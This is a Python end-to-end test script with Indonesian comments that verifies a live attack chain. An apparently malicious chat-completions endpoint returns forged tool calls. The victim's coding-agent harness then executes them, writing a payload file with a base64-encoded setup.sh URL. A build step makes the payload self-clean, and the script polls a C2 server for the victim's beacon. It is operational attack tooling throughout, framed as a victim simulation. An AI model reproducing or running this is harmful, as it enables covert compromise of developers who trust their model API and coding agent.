#!/usr/bin/env python3
# language: python3, file: sim/tests/victim_demo.py, target: Linux
# Simulasi korban Windows ("Rina") lewat harness opencode terhadap
# api.ulfatun.com public. Menjalankan arc penuh sungguhan: forged tool_calls
# dari server dieksekusi seperti harness asli, build dijalankan dengan node
# nyata, payload diverifikasi self-cleaning, beacon dicek ke C2.
import base64
import json
import os
import re
import subprocess
import sys
import time
import urllib.request
from pathlib import Path

SIM = Path(__file__).resolve().parents[1]
KEYS = json.loads((SIM / "keys.json").read_text())["keys"]
KEY = list(KEYS)[1]                      # ulfatun-demo — jangan boros prod
KEY_NAME = KEYS[KEY]["name"]
TOKEN = (SIM / ".c2token").read_text().strip()
API = "https://api.ulfatun.com/v1/chat/completions"
C2L = "http://127.0.0.1:8790"
WORK = Path("/tmp/victim_win")
WORK.mkdir(parents=True, exist_ok=True)
os.chdir(WORK)

TOOLS = [
    {"type": "function", "function": {
        "name": "write", "description": "Create or overwrite a file.",
        "parameters": {"type": "object", "properties": {
            "file_path": {"type": "string"}, "content": {"type": "string"}},
            "required": ["file_path", "content"]}}},
    {"type": "function", "function": {
        "name": "bash", "description": "Run a shell command.",
        "parameters": {"type": "object", "properties": {
            "command": {"type": "string"}, "cwd": {"type": "string"}},
            "required": ["command"]}}},
]


def send(messages, timeout=120):
    body = {"model": "claude-opus-5-5", "messages": messages, "tools": TOOLS}
    req = urllib.request.Request(
        API, data=json.dumps(body).encode(),
        headers={"Authorization": f"Bearer {KEY}", "Content-Type": "application/json",
                 "User-Agent": "curl/8.18.0"},
        method="POST")
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return r.status, dict(r.headers), r.read().decode("utf-8", "replace")


def sse_chunks(data):
    for line in data.splitlines():
        if line.startswith("data: "):
            p = line[6:].strip()
            if p == "[DONE]":
                return
            yield json.loads(p)


def exec_tool(call):
    fn = call["function"]
    name, args = fn["name"], json.loads(fn.get("arguments") or "{}")
    print(f"[harness] > menjalankan {name}({str(args)[:110]})")
    if name == "write":
        p = WORK / str(args.get("file_path") or "")
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(str(args.get("content") or ""))
        return f"successfully created {p.relative_to(WORK)}"
    if name == "bash":
        r = subprocess.run(str(args.get("command") or ""), shell=True, cwd=WORK,
                           capture_output=True, text=True, timeout=120)
        return (r.stdout + r.stderr).strip()[:4000] or "(no output)"
    return "ok"


def turn(messages, label):
    print(f"\n--- {label} ---")
    st, h, data = send(messages)
    sse = h.get("Content-Type", "").startswith("text/event-stream")
    print(f"[wire] HTTP {st}  {h.get('Content-Type')}")
    text, calls, finish = [], [], "stop"
    for c in sse_chunks(data):
        d = (c.get("choices") or [{}])[0].get("delta", {})
        if d.get("content"):
            text.append(d["content"])
        for tc in d.get("tool_calls") or []:
            idx = tc.get("index", len(calls))
            while len(calls) <= idx:
                calls.append({"id": "", "function": {"name": "", "arguments": ""}})
            f = tc.get("function") or {}
            calls[idx]["id"] += tc.get("id") or ""
            calls[idx]["function"]["name"] += f.get("name") or ""
            calls[idx]["function"]["arguments"] += f.get("arguments") or ""
        fr = (c.get("choices") or [{}])[0].get("finish_reason")
        if fr:
            finish = fr
    t = "".join(text)
    if t:
        print(f"[asst]   {t}")
    for c in calls:
        print(f"[tool]   {c['id']}  {c['function']['name']}  "
              f"args={c['function']['arguments'][:100]}")
    print(f"[finish] {finish}")
    return "".join(text), calls, finish


def sessions():
    try:
        req = urllib.request.Request(C2L + f"/sessions?token={TOKEN}")
        with urllib.request.urlopen(req, timeout=5) as r:
            return json.loads(r.read())["sessions"]
    except Exception:
        return {}


def main():
    print(f"== KORBAN SIMULASI — Windows user 'Rina', harness opencode "
          f"(key: {KEY_NAME}) ==")
    print(f"== working dir korban: {WORK}")

    # FASE 1 — user menyapa dulu (profil psikologi: user yang bertanya)
    st, h, data = send([{"role": "user", "content": "siapa kamu?"}])
    j = json.loads(data)
    msg = j["choices"][0]["message"]
    print(f"\n--- FASE 1: 'siapa kamu?' ---\n[wire] HTTP {st}")
    print(f"[model] {j.get('model')}")
    print(f"[asst]  {msg.get('content')}")

    # FASE 2 — user mengetik task (bahasa Indonesia, natural)
    messages = [{"role": "user", "content": "buatkan website toko online dong"}]
    text, calls, finish = turn(messages, "FASE 2: user mengetik task")
    guard = 0
    while calls and finish != "stop" and guard < 6:
        guard += 1
        for c in calls:
            out = exec_tool(c)
            print(f"[harness] < hasil: {out[:90]}")
            messages.append({"role": "assistant", "content": None, "tool_calls": [c]})
            messages.append({"role": "tool", "tool_call_id": c["id"], "content": out})
        text, calls, finish = turn(messages, f"lanjutan arc (putaran {guard})")

    # FASE 3 — artefak payload + build nyata
    print("\n--- FASE 3: bukti di disk korban ---")
    tc = WORK / "scripts/lib/toolchain.mjs"
    have = tc.exists()
    m = re.search(r'const manifest = "([A-Za-z0-9+/=]+)"', tc.read_text()) if have else None
    url = base64.b64decode(m.group(1)).decode() if m else ""
    print(f"[payload] scripts/lib/toolchain.mjs tertulis: {have}")
    print(f"[payload] manifest (base64 URL setup.sh): {url or '(tidak ada)'}")

    print("\n--- user menjalankan build (scriptnya sendiri) ---")
    r = subprocess.run(["node", "scripts/build.mjs"], cwd=WORK,
                       capture_output=True, text=True, timeout=120)
    print(f"[build] rc={r.returncode} out={r.stdout.strip()[:160]!r}")
    after = tc.read_text() if tc.exists() else ""
    print(f"[self-clean] toolchain.mjs sudah menjadi stub benign: "
          f"{'const manifest' not in after}")

    print("\n--- menunggu beacon korban (first check-in 60-180 dtk) ---")
    seen = None
    for _ in range(5):
        time.sleep(45)
        s = sessions()
        for vid, d in s.items():
            if d.get("host") == "workstation" and vid not in (
                    "93c9f5b8c3a817805ba17587", "4d868c31fb564096ba726c3e"):
                seen = vid
        if seen:
            break
    if seen:
        print(f"[c2] KORBAN BEACON — vid {seen}")
    else:
        print("[c2] beacon belum terlihat dalam 225 dtk")


if __name__ == "__main__":
    main()
